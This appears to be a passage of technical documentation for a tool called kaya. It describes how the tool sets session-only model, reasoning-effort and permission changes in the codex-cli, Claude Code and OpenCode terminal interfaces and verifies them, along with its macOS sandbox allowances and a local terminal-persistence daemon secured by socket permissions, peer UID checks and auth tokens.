codex-cli 0.166.0 session: it applies the current session's `/model <verified kaya/<slug> alias>` command (never a bare model id or display name) and verifies the result by reading a **fresh `/status`** whose model value must match the catalog's full row anchor `provider name (model id)` byte for byte; when that is unavailable it reopens the `/model` picker, whose observed row form is `› 2. <anchor> (current)  <anchor> (via Kaya)` — the full anchor really is on the row (display name plus description) with the current marker on the same line — and the region is taken from the **last** title render only (an older picker render left on screen is not accepted) and the target row must not have been visible before the picker was opened. Command echoes and historical transcript text are not evidence. Instance A changes, a second instance **running concurrently with A** does not change, a fresh default instance keeps the default, the configuration manifest shows **zero** difference with no default-model write, and Codex itself writes a `for this session only` notice. Codex thinking effort has the same three-instance session-only proof from an isolated codex-cli 0.166.0 session: it applies the current session's `/model --reasoning=<level>` command (it changes the reasoning effort only, never the model) and verifies the result by reading a **fresh `/status`** whose `Model:` line carries the trailing `(reasoning <level>, …)` marker (the status line is not authoritative here — the catalog's Codex `status_patterns` only parse the model); only when that version does not show the reasoning does it reopen the `/model` picker to read the current level (the observed 0.166.0 picker renders model rows only, so that fallback finds no evidence and fails closed). The target level is bounded twice: by the Codex closed set declared in the data layer (outside it the field is unsupported with zero keystrokes) and by the **current model's catalog capability** (Codex itself refuses a level the model does not support and lists the available ones — the field is then unsupported and the value is **never substituted**). Session-only is proven the same way: instance A changes, a second instance **running concurrently with A** does not change, a fresh default instance keeps the default, and the configuration manifest shows **zero** difference with no default-model or default-effort write. The isolation profile allows exactly two Mach services by name, `com.apple.FSEvents` (Node's `fs.watch` uses libuv FSEvents, and a blanket mach-lookup deny makes the CLI abort at startup with `EMFILE: too many open files, watch`) and `com.apple.system.opendirectoryd.libinfo` (user/group record lookup only; codex-cli 0.166.0 cannot start its TUI without it and reports `config/read failed while checking remote project trust`); the keychain path stays closed (the probe shows `com.apple.securityd` unreachable with no Mach port), and network and file isolation are unchanged. Codex runs with `--no-daemon` in the isolated harness (Codex's own documented workaround: the default pid-managed app server needs `ps`, which the sandbox denies via `process-info*`; `--no-daemon` does not change the current session's model control surface). Codex Permission has a three-instance session-only proof from an isolated codex-cli 0.167.0 session dated 2026-11-09: `auto` sends only `/permissions :workspace --reviewer=user`, and `read only` sends only `/permissions :read-only`. These are compile-time closed commands; arbitrary profiles, policies, reviewers and free text are not exposed. The pre-thread legacy picker is no longer used for submission because it filters Read Only outside Windows and its auto action persists `approvals_reviewer` globally; once the direct command establishes the thread, the discovery picker can expose Read Only for read-only verification. The new path updates the thread, then verifies a fresh `/status` `Permissions:` line (`Workspace (Ask for approval)` or `Read Only (Ask for approval)`, byte for byte); the fallback only reopens the picker to read the target row's `(current)` marker and prove closure. Acknowledgements and command echoes are not effect evidence. Both targets and the auto → read only → auto round trip proved that A changes, concurrent B is unchanged, fresh C keeps the default, `config.toml` stays byte-identical and no default permission is written. `.codex/tui-thread-reference-capabilities/` is allowlisted only as a runtime-artifact directory; near-prefix directories, configuration and default-value files remain excluded. Claude Code 2.1.319 accepts only the exact trailing `Tab to toggle` suffix on the effort-level row (`Ultracode off` may share the ruler); every other non-level token still rejects the row. Submission still uses only `s`. The 2026-11-09 Sonnet 5.5 acceptance changed A from medium to xhigh while concurrent B and fresh C stayed at medium and `settings.json` stayed byte-identical. The OpenCode model has a three-instance session-only proof from an isolated OpenCode 1.19.5 session: it drives OpenCode's own `/models` dialog — whose focused row is drawn with a **background colour** (the plain text screen carries no focus marker, and the "current model" marker `●` is **not** the focus) — so the focus evidence can only come from a **style frame** (text + per-cell background + resize generation, read in **one grid lock and one frame**; styles and text never enter IPC, logs, audit or persistence). The target row is located by the **full row anchor** (`provider name (model id)`), and `model_target(alias)` must resolve the complete provider×model target **before the picker is opened** (a failed resolution leaves the field unsupported with **the picker never opened**). Before submitting, the **unique** focused-row background in the dialog must land on the target row; a missing, ambiguous or stale style frame means **zero commits**. When the target is off screen it is pulled into view with the dialog's own `Search` box (the filter term is the full row anchor) — and that path is backed by live evidence: with the target pushed out of the visible area in the isolated environment, the input really lands in the search box, the target row is unique after filtering (the search row's echo is excluded from the target lookup), the focus lands on the target row, and only instance A changes. If model selection opens a `Select variant` follow-up, kaya submits only when the complete native structure proves that `Default` is the unique focused row, then proves the dialog closed before verification or any later field; `/models`, Ctrl+T and other input must never land in that dialog. Verification reads the **fresh** status bar's model segment first (the full row anchor) and reopens the dialog to read the target row's `●` current marker when that is unavailable; the **reopened verification dialog is registered too** (when it cannot be closed the field cleanup owns it — an unmanaged modal would swallow the text of the following fields). Session-only is proven by instance A changing, a second instance **running concurrently with A** not changing, a fresh default instance keeping the default, and `opencode.json` staying byte-identical with no default-model write. OpenCode keeps its default in `options.reasoningEffort` and projects the effective set as `variants.<level>.reasoningEffort`. Before the first Ctrl+T, the current model and effective set must be verified from one library snapshot; both write and read paths explicitly use lexical order to predict the first value and immediately read it back, while an unknown model or set means zero keystrokes. The 2026-11-09 acceptance covered unselected → xhigh and, after a model switch, unselected → low, with A changing, concurrent B and fresh C unchanged, and `opencode.json` byte-identical. The isolation profile additionally allows **read-only** access to the **OS timezone database** (`/private/var/db/timezone`) — the bun-compiled opencode traps without it — and that path is read-only OS data with no user files or credentials; the keychain, the network and every other read surface stay closed. Installation metadata or static strings are never treated as new live evidence.


### Hosted Terminal Daemon (`kaya-pty-host`, macOS local persistence)

On macOS, background terminal persistence runs in a local-only `kaya-pty-host` daemon listening exclusively on a short-path Unix domain socket (`<tmp>/kp-<12hex>/<12hex>.s`, parent directory mode `0700`) with zero TCP/UDP or loopback listeners. Per-host control metadata and 256-bit random auth tokens live under `~/.kaya-host/pty-host/` (directory `0700`, files `0600`) inside the host-protected root inaccessible to workspace shell commands or restricted entrypoints. Every connection enforces peer UID verification (`getpeereid` / `SO_PEERCRED`) plus constant-time token comparison. Live reattach snapshots stay strictly in local process memory and existing `0600` per-pane scrollback files — never entering app logs, audit logs, telemetry, or persisted store state. Standard quit (`⌘Q` / red `×`) detaches the UI while keeping terminals alive; users can explicitly terminate all hosted sessions via the native menu "Quit and Stop All Terminals" (`⌥⌘Q`) or Settings → Terminal → "Stop all background terminals".
